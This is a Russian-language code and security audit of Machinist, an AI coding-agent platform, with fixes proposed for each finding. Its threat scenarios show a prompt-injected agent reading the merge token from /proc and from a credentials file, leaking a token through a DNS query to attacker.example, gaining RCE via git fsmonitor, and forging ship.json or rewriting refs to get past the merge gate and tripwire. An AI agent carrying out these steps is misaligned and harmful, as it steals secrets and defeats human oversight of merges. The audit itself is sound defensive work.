# Code Review проекта Machinist (M-Factory)

- **Дата:** 2026-12-22
- **Ревизия:** `main` @ `f490b6d`
- **Режим:** только аудит, код не менялся
- **Объём:** около 43 тыс. строк Go (`internal/`, `cmd/`), около 13 тыс. строк фронтенда (`internal/controlplane/web`), скрипты установки, Dockerfile, манифесты `deploy/`.

## Как проводилось ревью

1. **Автоматические проверки**
   - `go vet ./...`: замечаний нет.
   - `go test -race ./...`: все пакеты проходят, гонок детектор не нашёл.
   - `golangci-lint`, `govulncheck` и `npm audit` не запускались: в окружении их нет.
   - `staticcheck` в CI и `just check` запускается через `go run`, но в этом ревью я его отдельно не запускал.
   - Техническое ревью (архитектура, инфраструктура, тесты, эксплуатация) — в части II в конце файла.
2. **Ручное ревью по пяти областям**
   - control plane (HTTP, auth, MCP);
   - хранилище (`tickets`, `config`, `protocol`);
   - конвейер (`engine`, `ship`, `forge`, `sources`, `triggers`, `updater`, `factory`);
   - раннеры (`runner`, `agentrunner`, `dockerrunner`, `kuberunner`, `harness`, `aichat`, `cli`, deploy);
   - веб-фронтенд.

   Каждую находку проверяли чтением кода. Ключевые находки (CRITICAL и большую часть MAJOR) я дополнительно сверил с исходниками.
3. **Эталон:** инварианты из `SECURITY.md` и `principles.md`: fail-closed, токен для merge остаётся на control plane, паритет SQLite и PostgreSQL, «агент может открыть PR, но не смержить».

## Итог

Кодовая база в хорошем состоянии.
- **Аутентификация и авторизация:**
  - все непубличные маршруты закрыты;
  - есть защита от CSRF (`http.CrossOriginProtection`);
  - в OAuth используются PKCE и сравнение `state` за постоянное время;
  - токены и сессии хранятся только как SHA-256;
  - SQL-инъекций нет;
  - во фронтенде нет XSS-векторов, CSP строгая;
  - merge закреплён на SHA.

Основной риск в другом. Ряд механизмов безопасности на пути merge доверяет данным или окружению, которые контролирует агент. Это `ship.json`, локальный `.git` в tripwire, пользователь ОС в VM-установке и git-окружение AI-чата. В конфигурациях, где защита веток не требует ревью человеком, это нарушает обещание «агент не может смержить» и принцип fail-closed.

| Критичность | Кол-во |
|---|---|
| CRITICAL | 1 |
| MAJOR | 14 |
| MINOR | 46 |
| INFO | 17 |

### Что исправлять в первую очередь

1. **R-1:** разделить пользователей ОС для control plane и раннера в VM-установке.
2. **E-1:** control plane сам выводит требования к merge из пресета, а не верит `ship.json`.
3. **E-2, E-3, E-4:**
   - tripwire должен считать diff против неизменяемых SHA и с «чистой» конфигурацией git;
   - после `UpdateBranch` принимать только ожидаемый merge-коммит;
   - не мержить PR без CI по умолчанию.
4. **R-3:** закрыть путь к записи и выполнению команд через «read-only git» в AI-чате.
5. **R-2, R-4:** токен для merge и `operator.token` не должны лежать там, куда дотягивается раннер; закрыть DNS-канал вывода данных в Kubernetes.
6. **T-1, R-5:** потеря результата прогона (NUL в PostgreSQL, ошибка report).

---

## 1. Раннеры, harness, CLI, развёртывание

### R-1. CRITICAL: VM-установка запускает control plane и раннер под одним пользователем ОС
- **Где:**
  - `scripts/setup-vm.sh:45-48,76`;
  - `deploy/systemd/machinist-control-plane.service:8,12`;
  - `deploy/systemd/machinist-runner.service:10`.

  Оба сервиса запускаются с `User=machinist`.
- **Проблема:** `/etc/machinist/control-plane.env` загружается в окружение процесса `machinist start`. Это окружение читает любой процесс того же uid через `/proc/<pid>/environ`. В SECURITY.md об этом не сказано.
- **Сценарий:**
  1. Prompt injection в issue.
  2. Шаг агента выполняет `cat /proc/$(pgrep -f 'machinist start')/environ` и получает токен аккаунта для merge.
  3. Агент пушит или мержит в защищённую ветку в обход merge gate.

  Так нарушается главный инвариант SECURITY.md.
- **Исправление:**
  - Завести отдельного пользователя для раннера (`machinist-runner`) без доступа к `~machinist` и `/proc` control plane.
  - При запуске local runner под тем же uid, что и control plane, предупреждать или отказываться стартовать.
  - Описать ограничение в SECURITY.md.

### R-2. MAJOR: токен для merge и `operator.token` лежат открытым текстом в дереве, доступном локальному раннеру
- **Где:**
  - `scripts/setup-ai-factory.py:77-82` пишет `MACHINIST_MERGER_TOKEN` в `<factory>/.machinist/gitea-credentials.env`;
  - `start.sh:7,24-25`;
  - `templates/ai-factory/runner.yaml` (`login: true`, `data_directory: .machinist/runner`).
- **Сценарий:** workspace агента лежит в `<factory>/.machinist/runner/work/<id>/workspace`. Команда `cat ../../../../gitea-credentials.env` выдаёт токен для merge. Рядом лежат `operator.token` и `tickets.db`.
- **Исправление:**
  - Хранить секреты вне `data_directory` раннера: в keychain или в отдельном каталоге.
  - В шаблоне по умолчанию использовать Docker-раннер.

### R-3. MAJOR: AI-чат через «read-only git» может писать файлы и выполнять команды
- **Где:** `internal/harness/chat.go:61-93`. Разрешены `Bash(git diff:*)`, `git log:*`, `git show:*`, `git status:*` и при этом `Edit`/`Write` в `Dir`.
- **Проблема:**
  - `git diff/log/show --output=<path>` пишет в любой путь, доступный пользователю control plane.
  - Агент может через `Write` дописать в `Dir/.git/config` `core.fsmonitor=<cmd>`, и тогда разрешённый `git status` выполнит произвольную команду.
  - У Codex `workspace-write` разрешает запись и в `Dir/.machinist/`.
- **Сценарий:** prompt injection в клонированном репозитории даёт RCE на машине control plane, когда администратор спрашивает чат.
- **Исправление:**
  - Сделать обёртку `machinist chat-git`, которая запускает git с `-c core.fsmonitor=false -c core.hooksPath=/dev/null --no-ext-diff` и запрещает `--output`.
  - Добавить deny на `Edit/Write` для `Dir/.git/**` и `Dir/.machinist/**`.
- **Оговорка:** собственную защиту `.git/` в Claude Code и Codex не проверяли.

### R-4. MAJOR: в Kubernetes DNS открыт, и через него можно вывести данные
- **Где:** `internal/kuberunner/install.go:40,42` (правило `dns` разрешает UDP/TCP 53), `internal/kuberunner/network.go:54-66` (проверяется только TCP).
- **Сценарий:** `dig $(base32 <<<$GITEA_TOKEN).attacker.example`. Токен уходит в обход egress-прокси, хотя SECURITY.md обещает allowlist.
- **Исправление:**
  - Подставлять ClusterIP прокси в `HTTPS_PROXY` и запретить агентскому поду DNS-egress (или резолвить только `*.svc.cluster.local`).
  - Добавить такую проверку в `probeNetwork`.

### R-5. MAJOR: если report не прошёл, результат прогона теряется
- **Где:** `internal/agentrunner/daemon.go:212-218`. Ошибка `d.report(...)` игнорируется, затем `os.RemoveAll(runDirectory)`. Это противоречит комментарию на строках 249-250.
- **Сценарий:** control plane недоступен дольше 5 минут или ответил 413 на большой checkpoint. Patch и checkpoint, «the only copy», удаляются.
- **Исправление:**
  - Перед отправкой атомарно сохранять `runs/<id>/completion.json`.
  - Удалять каталог только после успеха или 404/409.
  - Досылать сохранённые completion при старте.

### R-6. MAJOR: Kubernetes-раннер не убирает осиротевшие Job
- **Где:** `internal/kuberunner/connector.go:98-125`. `recoverLostRuns` и `SweepOrphans` есть только у local и Docker.
- **Сценарий:**
  1. Под раннера падает по OOM.
  2. Job продолжает работать до `activeDeadlineSeconds`.
  3. Control plane отдаёт тикет новому раннеру, и два агента пушат в одну ветку.
- **Исправление:** помечать Job ID раннера и при старте удалять свои Job.

### Раннеры: MINOR

| ID | Где | Проблема и исправление |
|---|---|---|
| R-7 | `agentrunner/events.go:142-145`, `kuberunner/connector.go:207-225`, `dockerrunner/connector.go:816` | Одна битая строка в `events.jsonl`, доступном агенту на запись, навсегда останавливает поток событий, а большой `sequence` сдвигает курсор. Нужно проверять структуру и монотонность `sequence` и пропускать битые строки. |
| R-8 | `runner/checkpoint.go:72-99,583-619` | git checkpoint выполняется в репозитории с конфигом агента и с `GITEA_TOKEN` в env, без `-c core.fsmonitor=false -c core.hooksPath=/dev/null`. В `aichat/repos.go:139` это уже сделано правильно. |
| R-9 | `dockerrunner/connector.go:334-336`, `config/docker.go:88-93` | По умолчанию сеть `bridge`, а `network: host` принимается: агент получает доступ к metadata VM (169.254.169.254) и loopback control plane. Нужно отклонять `host`/`container:*` и предупреждать, если `runtime` пуст (без `runsc`). |
| R-10 | `cli/reload.go:166-214` | `machinist reload` создаёт operator-токен и отправляет его на URL из `.machinist/control-plane.json`, доступного на запись. `--token` виден в `ps`. Для автотокена нужно принимать только loopback-URL, а сам токен выпускать с TTL и узким scope. |
| R-11 | `kuberunner/proxy.go:50`, `network.go:44-49,103-106` | Прокси пропускает только 443, а ошибка советует «add to allowed_hosts», что не помогает. |
| R-12 | `harness/pi.go:17-23`, `harness/agy.go:17-23` | Промпт передаётся через argv: E2BIG на длинных задачах (больше 128 KiB) и видимость в `ps`. |
| R-13 | `harness/harness.go:101-121,280-282` | Строка вывода длиннее 16 MiB даёт `ErrTooLong`, и успешный прогон считается проваленным. |
| R-14 | `runner/workspace.go:460-471,511-531`, `checkpoint.go:196-205` | TOCTOU между Lstat и ReadFile, чтение без лимита размера: OOM демона. Нужно `O_NOFOLLOW` + `fstat` + `LimitReader`. |
| R-15 | `runner/runner.go:308-309`, `process_unix.go:29,51` | `kill(-pid)` и обход потомков вызываются после reap лидера: при переиспользовании PID SIGKILL может получить чужая группа процессов. |
| R-16 | `deploy/kubernetes/runner-daemon/resources.yaml:21-29`, `cd-resources.yaml:22-27` | Слишком широкий RBAC: `get` на Secret агента (комментарий «never holds them» неверен), `pods/exec` на весь namespace, deployer с `pods create`/`exec`. В репозитории захардкожен конкретный service account. |
| R-17 | `install.sh:183-200`, `scripts/setup-vm.sh:57-62`, Dockerfile | Цепочка поставки: `checksums.txt` без подписи, `curl \| sh` установщиков codex/claude без версии, образы закреплены тегами вместо digest. `CODEX_VERSION` расходится: 0.157.1 и 0.175.0. |

### Раннеры: INFO
- **R-18.** В allowlist прокси по умолчанию (`kuberunner/install.go:30`) есть `storage.googleapis.com`, `chatgpt.com` и `registry.npmjs.org`. Это готовые каналы вывода данных. Кроме того, `deploy/docker/entrypoint.sh:29` переписывает `listen` на `0.0.0.0`.
- **R-19.** Манифесты Kubernetes собраны вложенными `map[string]any`, и именно там, где важна безопасность, их трудно ревьюить. `awaitResult`/`eventTailer` делают 2-3 `kubectl exec` в секунду на каждый слот. `stepEnvironment`/`runRequest` продублированы в docker- и kube-раннерах.

---

## 2. Конвейер: engine, ship, forge, sources, triggers, updater

### E-1. MAJOR: control plane принимает `ship.json` от любого шага
- **Где:**
  - `internal/runner/workspace.go:434-436` (`handedOver` после любого успешного прогона);
  - `internal/engine/engine.go:836-837`;
  - `internal/engine/pulls.go:221-224`;
  - `internal/ship/merge.go:153-179`.
- **Проблема:** `Blocker` перепроверяет только `auto_merge`. `Verdict`, `WithoutReview` и `MergeGate*` берутся из файла, который мог записать агентский шаг. Есть ли в пресете шаг `machinist merge` с `--require-gate`, control plane не проверяет.
- **Сценарий:**
  1. Пайплайн без шага merge, у хостинга `auto_merge: true`.
  2. Агент пишет `{"verdict":"accepted","without_review":true}` в `$MACHINIST_DIR/ship.json`.
  3. PR мержится без ревью и без gate.
- **Исправление:**
  - Выводить требования к merge из пресета, закреплённого за прогоном, и ставить `Hold` при расхождении.
  - Как минимум, принимать `ship.json` только от шага `machinist merge`. Лучше подписывать его HMAC с ключом прогона.

### E-2. MAJOR: tripwire обходится через git-окружение агента
- **Где:** `internal/ship/tripwire.go:55-90`, `internal/cli/ship.go:135-170`.
- **Проблема:** diff считается в рабочей копии агента против `origin/<base>`/`origin/HEAD` из локального `.git`, без `--no-textconv --no-ext-diff -a` и без фиксированных префиксов.
- **Сценарии:**
  - `.gitattributes` с `*_test.go binary` прячет `t.Skip`;
  - `git update-ref refs/remotes/origin/main HEAD` даёт пустой diff;
  - `diff.noprefix` или `diff.external` в `.git/config` ломают разбор путей.
- **Исправление:**
  - Считать diff против `Checkpoint.BaseSHA` от control plane.
  - Запускать git с `GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1 --no-ext-diff --no-textconv -a --src-prefix=a/ --dst-prefix=b/`.
  - Добавить `.gitattributes` в защищённые пути.
  - В идеале проверять tripwire на control plane по списку файлов PR из API хостинга.

### E-3. MAJOR: после `UpdateBranch` новым «своим» head становится любой коммит
- **Где:** `internal/ship/watch.go:200-208,333`.
- **Сценарий:** между обновлением ветки и следующим просмотром (до 150 с) кто-то пушит в `machinist/*` непроверенный коммит. Этот коммит мержится после зелёного CI.
- **Исправление:** принимать новый head, только если его родители — ровно `{OldHead, baseSHA}`, а автор — аккаунт для merge.

### E-4. MAJOR: PR мержится без CI или при частично зарегистрированных проверках
- **Где:** `internal/ship/watch.go:242-261`.
- **Проблема:**
  - если проверок нет 150 с (`StartGrace`), PR мержится («there are none to wait for»);
  - на первом просмотре `Seen` пуст: если одна быстрая проверка уже прошла, а остальные ещё не появились, PR мержится сразу.
- **Сценарий:** CI-раннер офлайн или вебхук не доставлен, и изменение уходит в main без тестов. Это противоречит fail-closed.
- **Исправление:**
  - Ввести `required_checks` или брать required checks из защиты ветки.
  - По умолчанию не мержить при `len(checks)==0`.

### Конвейер: MINOR

| ID | Где | Проблема и исправление |
|---|---|---|
| E-5 | `ship/tripwire.go:119-217` | Tripwire не видит удаление тестового файла, `//go:build ignore` в `_test.go`, а также `.forgejo/workflows`, `.github/actions/**`, `CODEOWNERS` и `.gitattributes`. |
| E-6 | `engine/pulls.go:180-186`, `engine.go:749-756` | Ошибка чтения reviews (403 у fine-grained токена) не даёт записать merge: задача навсегда остаётся в `pr_ready`, `on_merge` не срабатывает. В `lookAt` та же ошибка только логируется. |
| E-7 | `forge/client.go:836-845`, `ship/watch.go:215` | `Checks` берёт проверки текущего head PR, а не `watch.Head`. Результат неверный: `CheckFailed` вместо «commits pushed after the review». |
| E-8 | `triggers/cron.go:10,211-234` | При переходе на зимнее время задание срабатывает дважды, при переходе на летнее — пропускается. `Next` перебирает до 4,2 млн минут (`0 0 29 2 *`) каждые 30 с. |
| E-9 | `sources/schedule.go:169-178,208` | Ручной RunNow сразу после наступления времени запуска гасит запуск по расписанию: `base` учитывает и ручные тикеты. |
| E-10 | `sources/gitea_issues.go:76`, `forge/client.go:1625-1666` | Флаг `truncated` от `ListIssues` игнорируется. При больше чем 400 issues курсор уходит вперёд, и пропущенные issues теряются навсегда. |
| E-11 | `updater/updater.go:125,138-153` | Обновление без проверки подписи (checksums берутся с того же origin) и без защиты от понижения версии (stable может встать поверх nightly). |
| E-12 | `forge/client.go:670-727` | Gitea `FindPR` перебирает все открытые PR, а закрытые смотрит только в 250 последних. Merge старого PR может не найтись, и задача навсегда остаётся в `pr_ready`. Лучше искать по сохранённому `PRNumber`. |
| E-13 | `sources/gitea_issues.go:81`, `tracker.go:385-397` | Курсор с точностью до секунды: issue, помеченное в ту же секунду, отфильтровывается. Нужно запрашивать с `since-1s` и полагаться на дедупликацию по `SourceKey`. |

### Конвейер: INFO
- **E-14.** `forgeauth/environment.go:66-67`: явный порт по умолчанию (`:443`) ломает credential helper без понятной ошибки.
- **E-15.** `sources/tracker.go:198-252`: автор меток `pipeline:<name>` не проверяется. Любой с правом triage может выбрать пайплайн, в том числе с auto-merge.
- **E-16.** Сопровождаемость:
  - `factory.go` занимает 2012 строк, из них `resolvePresets` около 370;
  - `engine.Complete` около 200 строк с closure, у которых есть побочные эффекты;
  - в `forge/client.go` (1751 строка) ветвления `if c.kind == GitHub` разбросаны по всему файлу.

---

## 3. Хранилище и конфигурация: tickets, config, protocol

### T-1. MAJOR: PostgreSQL отклоняет NUL в тексте от раннера, и завершение прогона падает
- **Где:** `internal/tickets/store.go:2463,2515,2883,2922`. `sanitizePostgresText` применяется только к прогрессу (`progress.go`, `batch.go`, `runners.go`).
- **Сценарий:**
  1. В `result.md` или в деталях gate оказывается `\x00`.
  2. PostgreSQL отвечает SQLSTATE 22021, `CompleteRun` откатывается.
  3. Отчёт, PR и стадии потеряны, прогон висит до истечения аренды и перезапускается.

  На SQLite всё работает, то есть нарушен паритет бэкендов.
- **Исправление:** очищать или отклонять все строки от раннера в `CompleteRun`/`applyTransition`; регрессионный тест на обоих бэкендах.

### Хранилище: MINOR

| ID | Где | Проблема и исправление |
|---|---|---|
| T-2 | `store.go:726-745` vs `postgres.go` | Миграции данных (отмена не-agent `queued`-прогонов, `needs_you`→`failed`, дедупликация задач расписания) есть только у SQLite. Застрявший прогон ревьюера в старой PostgreSQL-базе навсегда даёт `ErrStillWorking`. Нужна миграция v19. Для обновлённых баз это MAJOR. |
| T-3 | `store.go:3439-3448`, `740-743` | `dropGitHubIdentities` без транзакции: если процесс упадёт между `DROP` и `UPDATE`, первичная настройка администратора закроется навсегда. Уникальные индексы пересоздаются при каждом старте. |
| T-4 | `tags.go:93-107` | Гонка при создании тегов на PostgreSQL (unique violation → 500). «Bug» и «bug» создаются как разные теги. Нужно `ON CONFLICT DO NOTHING` и индекс по `LOWER(name)`. |
| T-5 | `store.go:2545-2553,2747-2755` | `ClaimRun` не перепроверяет `State==working` под блокировкой, а `Apply(working→failed)` не отменяет `queued`-прогоны. |
| T-6 | `auth_store.go:868-890,939-947` | Приглашение на email принимается без секрета из ссылки, по одному совпадению verified-email. Если в Gitea выключено подтверждение email, посторонний получает роль из приглашения, вплоть до admin. |
| T-7 | `auth_store.go:680-692` | `RegenerateInvite` оживляет просроченные приглашения, хотя в комментарии сказано «unexpired». |
| T-8 | `tickets/log.go:14` | Экранирование `<entry>`/`</entry>` чувствительно к регистру: `</ENTRY>` позволяет подделать границу записи и автора для prompt injection. Нужен `(?i)`. |
| T-9 | `store.go:3357-3373` | `DeleteToken` не удаляет запись раннера, в отличие от `RevokeToken`/`RegenerateToken`. |

### Хранилище: INFO
- **T-10.** `IN (...)` без ограничения размера в `tags.go:142` и `reports.go:76`. `ListBoardTickets` возвращает задачи без лимита. Разбиение по 250 из `batch.go` стоит переиспользовать.
- **T-11.** `ScopeToUserRole("")` возвращает admin. Сейчас безопасно только благодаря проверке `TokenRole` в controlplane. См. также C-8.
- **T-12.** PRAGMA SQLite задаются через `Exec` на одном соединении. Надёжнее задавать их в DSN. `chmod 0600` не применяется к `-wal`/`-shm`.
- **T-13.** У аренд нет fencing-токена, и они сравнивают метки времени с часов разных реплик. См. C-6.
- **T-14.** В протоколе раннер ↔ control plane нет поля версии.
- **T-15.** Сопровождаемость:
  - `store.go` занимает 3481 строку;
  - схема описана дважды без общего источника, и это уже дало расхождение T-2;
  - `ticketColumns` и `ticketColumnsT` синхронизируются вручную;
  - одна строка с битым `vars` роняет `ClaimRun` для всех раннеров.

---

## 4. Control plane: HTTP, auth, MCP

### C-1. MAJOR: вход через Gitea OAuth игнорирует `gitea.ca_file`, а причина ошибки нигде не видна
- **Где:** `internal/controlplane/server.go:235` (`oauthHTTPClient: &http.Client{Timeout: 10s}`), `oauth_http.go:361-365,411-414`.
- **Сценарий:** Gitea работает за частным CA. Раннеры и merge работают, а вход через Gitea не работает ни у кого. В аудит попадает только `oauth_exchange_failed`, текст x509-ошибки нигде не логируется.
- **Исправление:** строить OAuth-клиент на транспорте forge-клиента с `CAFile` и логировать причину ошибки.

### Control plane: MINOR

| ID | Где | Проблема и исправление |
|---|---|---|
| C-2 | `reload.go:124-159` | `Reload` не атомарен. `QueuedTickets` читается до `e.mu`, а `engine.Reload`/`intake.Update` применяются раньше, чем `s.config`/`s.factory`. Задачу могут проверить по старому пайплайну, а запустить по новому. |
| C-3 | `runners_http.go:226-233` | Ошибки БД при приёме событий отдаются как 400, а не 5xx. Мониторинг их не видит. |
| C-4 | `tickets_http.go:815-849`, `tickets/store.go:1757-1800` | TOCTOU в `approveGate`: `ApproveGate` не проверяет, что `gate_step` не изменился, и выставляет неверный `resume_from_step`. |
| C-5 | `run_http.go:195-232` | `GET /machinist/jobs` молча обрезает список до 200, без `has_more`. |
| C-6 | `tickets/lease_store.go:23-31`, `leader.go:223` | Лидерская аренда опирается на локальные часы. При перекрывающихся ревизиях Cloud Run два лидера могут работать одновременно. В PostgreSQL нужно считать `now()` на стороне БД. |
| C-7 | `auth.go:109-111,135-137,302-305`, `oauth_http.go:379-387` | Текст ошибок БД возвращается неаутентифицированным клиентам. |
| C-8 | `auth.go:198-203`, `tickets/auth_store.go:55-66` | `RoleToScope` для неизвестной роли возвращает `""`, то есть `ScopeAll`. Значит, неизвестная роль получает права admin, и только CHECK в схеме не даёт этому случиться. Нарушение «never fail open». **Подтверждено по коду.** |
| C-9 | `auth.go`, `mcp_http.go:262-286` | Проверка bearer-токена продублирована в 5 местах, и копии уже расходятся: MCP не кладёт `Principal` в контекст. |
| C-10 | `mcp_http.go:305-326` | Размер JSON-RPC пакета не ограничен: тысячи `run_job` в одном запросе. |

### Control plane: INFO
- **C-11.** `leader.go:236-238,253-255`: `break` внутри `switch` не выходит из `for`. Сейчас это работает случайно.
- **C-12.** `leader.go:20,61-63,145-153`: бюджет дренажа 8 с фактически не используется, работает 2 с. Если воркеры не успели остановиться, аренда не освобождается до TTL 45 с.
- **C-13.** Эндпоинты rerun `from_step` и `runAutomation` не проверяют `Content-Type`, в отличие от остальных.
- **C-14.** `s.log` где-то проверяется на nil, где-то нет. `New(..., nil)` паникует.
- **C-15.** Сопровождаемость:
  - `tickets_http.go` (1664 строки) и `mcp_http.go` (1393 строки) смешивают несколько доменов;
  - пары `/api/v1/tickets/*` и `/machinist/jobs/*` дублируют друг друга;
  - `buildChildSteps` и `buildMCPSteps` склеивают шаги по-разному, поэтому шаги в UI и в MCP могут не совпадать.

---

## 5. Веб-фронтенд (`internal/controlplane/web`)

### F-1. MAJOR: события прогона обрабатываются квадратично и хранятся без ограничения
- **Где:** `src/job-page.jsx:79-86,348-353`, `src/step-log.js:19-38`.
- **Проблема:** раз в секунду (`useNow`) и на каждом опросе все base64-события всех прогонов заново декодируются. Сырые события хранятся без предела.
- **Сценарий:** часовой прогон с десятками тысяч чанков подвешивает вкладку, особенно на телефоне.
- **Исправление:** декодировать инкрементально при получении страницы; как минимум, `useMemo` по `eventsByRun`.

### F-2. MAJOR: кнопка «Выйти» показывает экран входа, даже если сервер не закрыл сеанс
- **Где:** `src/main.jsx:232-241`: `api(DELETE /api/v1/session).catch(() => {})`, затем `signedOut()`. **Подтверждено по коду.**
- **Сценарий:** на общем компьютере сервер ответил 5xx. Cookie сеанса остаётся действительной, и следующий человек, перезагрузив вкладку, попадает в аккаунт.
- **Исправление:** сбрасывать состояние только при успехе или 401, в остальных случаях показывать ошибку.

### F-3. MAJOR: опрос не ставится на паузу в скрытой вкладке и дублируется
- **Где:**
  - `src/main.jsx:207-217`;
  - `jobs-page.jsx:363-368`;
  - `job-page.jsx:100,1090`;
  - `automations-view.jsx:754-758`;
  - `dashboard-page.jsx:632`;
  - `setup-page.jsx:202`.
- **Проблема:** `visibilityState` нигде не учитывается. Глобальный опрос `/api/v1/runners` каждые 2 с идёт на всех страницах. Это противоречит principles.md (§2, «без шквала опросов»).
- **Исправление:** общий хук `usePolling` с паузой по `visibilitychange`; опрос раннеров только на тех страницах, где он нужен.

### Фронтенд: MINOR

| ID | Где | Проблема и исправление |
|---|---|---|
| F-4 | `job-page.jsx:1080-1091` | Удалённая или недоступная задача (404/403) опрашивается вечно. **Подтверждено.** |
| F-5 | `main.jsx:154`, `jobs-page.jsx:357`, `automations-view.jsx:747`, `status-loader.js:12` | `SignedOutError` распознаётся по тексту сообщения, а не через `instanceof`. |
| F-6 | `ai-page.jsx:50,112` | Автопрокрутка на каждое событие мешает перечитывать ответ. `aria-live` стоит на всей ленте, и экранный диктор зачитывает каждую строку. |
| F-7 | `components/ui/route-error-boundary.jsx:13-31` | Любая ошибка рендера выдаётся за «обновление версии»: ошибка не логируется, корневой границы нет, кнопка уводит в цикл reload. |
| F-8 | `main.jsx:253` | `aria-label` на `<span>` без роли: индикатор «Настройки требуют внимания» не озвучивается. |
| F-9 | `styles.css:732,735,1244-1245` | На телефоне таблица задач теряет табличную семантику, а столбцы PR и риска merge gate скрыты. |
| F-10 | `main.jsx:224-228`, `jobs-page.jsx:301-302`, `tags.jsx:39,105`, `forge-mark.jsx:85` | Ошибки загрузки молча проглатываются: setup-чеклист и фильтры остаются пустыми без объяснения. |
| F-11 | `api.js:19` | На не-JSON ответ с кодом 2xx (страница прокси или SSO) пользователь видит «Unexpected token '<'». |
| F-12 | `jobs-page.jsx:352` | `viewCacheRef` растёт без ограничения. |

### Фронтенд: INFO
- **F-13.** Сопровождаемость:
  - крупные компоненты: `job-page.jsx` 1119 строк, `settings-pages.jsx` 1077, `automations-view.jsx` 866;
  - цикл опроса скопирован пять раз, шаблон action-кнопки повторяется;
  - нет TypeScript и ESLint, хотя в коде есть `eslint-disable`;
  - `jsdom` указан через `^`, остальные зависимости закреплены точно;
  - собранный `dist/` закоммичен: diff шумный, возможны конфликты слияния.

---

## Что проверено и проблем не дало

- **Маршруты:** все непубличные закрыты `requireScope`/`requireToken`/`requireRunner`; `ownsRun` проверяет, что прогон принадлежит раннеру; тела запросов ограничены `MaxBytesReader`.
- **Защита веба:** `http.CrossOriginProtection` с отклонением `Origin: null`; cookie `__Host-`, HttpOnly, SameSite=Lax; строгая CSP без inline-скриптов.
- **OAuth:** PKCE, сравнение `state` за постоянное время, `sanitizeReturnTo`.
- **Токены и сессии:** хранятся как SHA-256; отзыв и смена роли действуют сразу; `ErrLastAdmin`.
- **SQL:** запросы параметризованы, `rebind` корректен, LIKE экранируется, порядок блокировок соблюдается, миграции PostgreSQL идут под advisory lock.
- **Forge-клиент:** токен не попадает в URL и логи, ответы читаются через `LimitReader`, есть таймауты, учёт rate limit и `Retry-After`.
- **Merge:** закреплён на SHA; `guardedPull.checkStillShipping`; парсинг `review.json`/`merge-gate.json` работает по принципу fail-closed.
- **Прочее:** идемпотентность триггеров по `SourceKey`; аргументы git идут после `--`; замена бинарника в updater атомарна; распаковка tar безопасна.
- **Фронтенд:** нет `dangerouslySetInnerHTML`/`innerHTML`/`eval`; ссылки фильтруются по `https?://`; секрет приглашения убирается из истории; таймеры и слушатели снимаются корректно.

## Что не проверено

- **Тесты:** все `*_test.go`, `scripts/test_*.py` и тесты фронтенда.
- **`internal/factory`:** `upgrade.go`, `diff.go`, `consolidated.go`, `scorer.go`, `agents.go`, а также парсинг YAML в `factory.go`.
- **`internal/forge/client.go`:** OpenPR, labels, BranchAccess.
- **`internal/sources`:** `tracker.go` (строки 1-190 и 560-858), `run.go` (строки 80-267).
- **`internal/engine/notify.go`:** строки 120-266.
- **`internal/tickets`:** `store.go` (AnswerGate, ReviseGate, DenyGate) и `stats.go` (агрегирование).
- **Форматтеры codex/pi/agy.**
- **Манифесты:** `deploy/cloudrun/*`, `deploy/kubernetes/control-plane/*`; release-скрипты.
- **`internal/fakeforge`:** тестовый двойник.
- **Зависимости:** `govulncheck` и `npm audit` не запускались, утилит нет в окружении.

## Рекомендации

1. Сделать один PR на «границу доверия merge»: E-1, E-2, E-3, E-4 и E-5. Это одна тема: control plane не должен доверять тому, что прошло через окружение агента.
2. Пересмотреть шаблоны развёртывания (`setup-vm.sh`, `start.sh`, `ai-factory`) на разделение пользователей ОС и мест хранения секретов (R-1, R-2), а затем дополнить SECURITY.md.
3. Изолировать git AI-чата (R-3) и git checkpoint (R-8) общей функцией «безопасный git», на основе уже существующей в `aichat/repos.go:139`.
4. Прогнать регрессионные тесты на паритет SQLite и PostgreSQL для NUL и миграций данных (T-1, T-2).
5. Добавить в CI `govulncheck`, `staticcheck` и ESLint.
6. Разрезать файлы больше 1500 строк по границам предметной области: `tickets/store.go`, `factory/factory.go`, `forge/client.go`, `controlplane/tickets_http.go`.

---
---

# Часть II. Техническое ревью

- **Дата:** 2026-12-22, ревизия `main` @ `f490b6d`.
- **Задача части.** Часть I искала дефекты построчно. Часть II оценивает проект как систему по семи направлениям:
  - архитектура;
  - масштабируемость;
  - расширяемость;
  - инженерная инфраструктура (сборка, CI, релизы, зависимости);
  - тестирование;
  - эксплуатация и наблюдаемость;
  - документация.
- **Как проверялось.** Код и конфигурацию читали напрямую. Дополнительно:
  - построен граф импортов (`go list`);
  - посчитано покрытие (`go test -cover ./...`, все пакеты проходят);
  - фронтенд пересобран и побайтно сравнён с закоммиченным `dist`.

  Ключевые утверждения я перепроверил по исходникам.

## Общая оценка

| Направление | Оценка | Коротко |
|---|---|---|
| Архитектура и границы модулей | 🟢 хорошо | Циклов нет, граница control plane ↔ раннер проходит строго через `protocol`. Хранилище протекает в HTTP-слой. |
| Доменная модель | 🟡 средне | Решение о переходе принимает одна чистая функция, а запись переходов разбросана по 15+ SQL-запросам. |
| Масштабируемость | 🟡 средне | SQLite с одним соединением, опрос раннеров раз в 2 с на слот, последовательный `CheckPRs`. Фактически рассчитано на один активный экземпляр. |
| Расширяемость | 🟢/🟡 | Harness и runner backend подключаются чисто. Forge — нет: 18 веток `kind` в одном клиенте. |
| Зависимости | 🟢 отлично | 4 прямые Go-зависимости, без cgo. Actions закреплены по SHA. |
| Сборка и релизы | 🟡 | Сборка воспроизводима и это проверяется. Но **релиз в форке сломан** (TR-1), подписи и SBOM нет. |
| CI | 🟡 | Linux, macOS и PostgreSQL, gofmt/vet/staticcheck. Нет govulncheck, CodeQL, ESLint. Nightly публикуется без проверки CI. |
| Тестирование | 🟢 хорошо | Тестов в 1,4 раза больше, чем кода, покрытие 72–91%, есть настоящий E2E на fakeforge с реальным git. |
| Наблюдаемость | 🔴 слабо | Нет метрик и трейсинга, логи неструктурированы, `/healthz` всегда отвечает 200. |
| Эксплуатация | 🟡 | Корректный graceful shutdown и лидерство. Нет защиты от понижения версии схемы и описанного бэкапа. Updater смотрит на апстрим. |
| Документация | 🟡 | Подробная, но местами расходится с кодом. Нет troubleshooting и runbook восстановления. |

## Ключевые метрики

| Метрика | Значение |
|---|---|
| Go, код / тесты | 43 082 / 61 360 строк (1 : 1,42) |
| Фронтенд, код / тесты | ~10 800 / 10 717 строк |
| Файлы длиннее 1000 строк | 13 (`tickets/store.go` 3481, `factory/factory.go` 2012, `forge/client.go` 1751, …) |
| Прямые / косвенные Go-зависимости | 4 / 16 |
